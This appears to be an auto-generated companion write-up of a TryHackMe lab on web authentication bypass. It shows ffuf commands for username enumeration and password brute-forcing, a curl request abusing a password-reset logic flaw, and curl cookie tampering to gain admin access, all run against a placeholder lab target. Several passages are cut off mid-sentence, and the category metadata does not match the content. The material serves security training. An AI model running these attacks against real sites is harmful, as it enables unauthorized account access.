# Authentication Bypass

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5FD3F51446034BB5`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: Authentication Bypass.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Authentication%20Bypass.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: osint

**Category:** `osint`
**Subcategory:** `username_investigation`
**Platform:** Unknown
**Difficulty:** 

## Description

In this room, we will learn about different ways website authentication methods can be bypassed, defeated or broken. These vulnerabilities can be some of the most critical as it often ends in leaks of customers personal data. Start the machine and then proceed to the next task.

## Concept

In this room, we will learn about different ways website authentication methods can be bypassed, defeated or broken. These vulnerabilities can be some of the most critical as it often ends in leaks of customers personal data. Start the machine and then proceed to the next task.

## Objective

Reproduce the documented solution for Authentication Bypass and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Username Enumeration
- Brute Force
- Logic Flaw
- Cookie Tampering

## Tools

ffuf, curl, strings, file, cyberchef

## Phases

### enumeration: Username Enumeration

A helpful exercise to complete when trying to find authentication vulnerabilities is creating a list of valid usernames, which we'll use later in other tasks. Website error messages are great resources for collating this information to build our list of valid usernames. We have a form to create a new user account if we go to the Acme IT Support website (http://{target_ip}/customers/signup) signup page. If you try entering the username admin and fill in the other form fields with fake informati

Documented artifact:
┌──(kali㉿kali)-[/usr/share/seclists/Usernames/Names]
└─$ ffuf -w /usr/share/seclists/Usernames/Names/names.txt -X POST -d "username=FUZZ&email=x&password=<REDACTED_SECRET>" -H "Content-Type: application/x-www-form-urlencoded" -u http://{target_ip}/customers/signup -mr "username already exists"

        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       v1.5.0 Kali Exclusive <3
________________________________________________

 :: Method           : POST
 :: URL              : http://{target_ip}/customers/signup
 :: Wordlist         : FUZZ: /usr/share/seclists/Usernames/Names/names.txt
 :: Header           : Content-Type: application/x-www-form-urlencoded
 :: Data             : username=FUZZ&email=x&password=<REDACTED_SECRET>
 :: Follow re

### exploitation: Brute Force

Using the valid_usernames.txt file we generated in the previous task, we can now use this to attempt a brute force attack on the login page (http://{target_ip}/customers/login). A brute force attack is an automated process that tries a list of commonly used passwords against either a single username or, like in our case, a list of usernames. When running this command, make sure the terminal is in the same directory as the valid_usernames.txt file. Bruteforcing with ffuf user@tryhackme$ ffuf -w

**Expected:** ┌──(kali㉿kali)-[/usr/share/seclists/Usernames/Names]
└─$ ffuf -w /usr/share/seclists/Usernames/Names/valid_usernames.txt:W1,/usr/share/seclists/Passwords/Common-Credentials/10-million-password-list-top-100.txt:W2 -X POST -d "username=W1&password=W2" -H "Content-Type: application/x-www-form-urlencoded" -u http://{target_ip}/customers/login -fc 200

        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       v1.5.0 Kali Exclusive <3
________________________________________________

 :: Method           : POST
 :: URL              : http://{target_ip}/customers/login
 :: Wordlist         : W1: /usr/share/seclists/Usernames/Names/valid_usernames.txt
 :: Wordlist         : W2: /usr/share/seclists/Passwords/Common-Credentials/10-million-password-list-top-100.txt

### analysis: Logic Flaw

What is a Logic Flaw? Sometimes authentication processes contain logic flaws. A logic flaw is when the typical logical path of an application is either bypassed, circumvented or manipulated by a hacker. Logic flaws can exist in any area of a website, but we're going to concentrate on examples relating to authentication in this instance. Logic Flaw Example The below mock code example checks to see whether the start of the path the client is visiting begins with /admin and if so, then further chec

Documented artifact:
┌──(kali㉿kali)-[/usr/share/seclists/Usernames/Names]
└─$ curl 'http://{target_ip}/customers/reset?email=robert%40acmeitsupport.thm' -H 'Content-Type: application/x-www-form-urlencoded' -d 'username=robert'

    Acme IT Support - Customer Login
    
    
    
        
        
    

    
        
            
                
                    Toggle navigation
                    </spa

**Expected:** shown to the client.

### analysis: Cookie Tampering

Examining and editing the cookies set by the web server during your online session can have multiple outcomes, such as unauthenticated access, access to another user's account, or elevated privileges. If you need a refresher on cookies, check out the HTTP In Detail room on task 6. Plain Text The contents of some cookies can be in plain text, and it is obvious what they do. Take, for example, if these were the cookie set after a successful login: Set-Cookie: logged_in=true; Max-Age=3600; Path=/ S

Documented artifact:
┌──(kali㉿kali)-[/usr/share/seclists/Usernames/Names]
└─$ curl http://{target_ip}/cookie-test
Not Logged In                                                                                           
┌──(kali㉿kali)-[/usr/share/seclists/Usernames/Names]
└─$ curl -H "Cookie: logged_in=true; admin=false" http://{target_ip}/cookie-test
Logged In As A User                                                                                           
┌──(kali㉿kali)-[/usr/share/seclists/Usernames/Names]
└─$ curl -H "Cookie: logged_in=true; admin=true" http://{target_ip}/cookie-test
Logged In As An Admin - <REDACTED_FLAG>

**Expected:** We see one cookie (logged_in), which appears to control whether the user is currently logged in or not, and another (admin), which controls whether the visitor has admin privileges.

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `Authentication Bypass.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Authentication%20Bypass.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
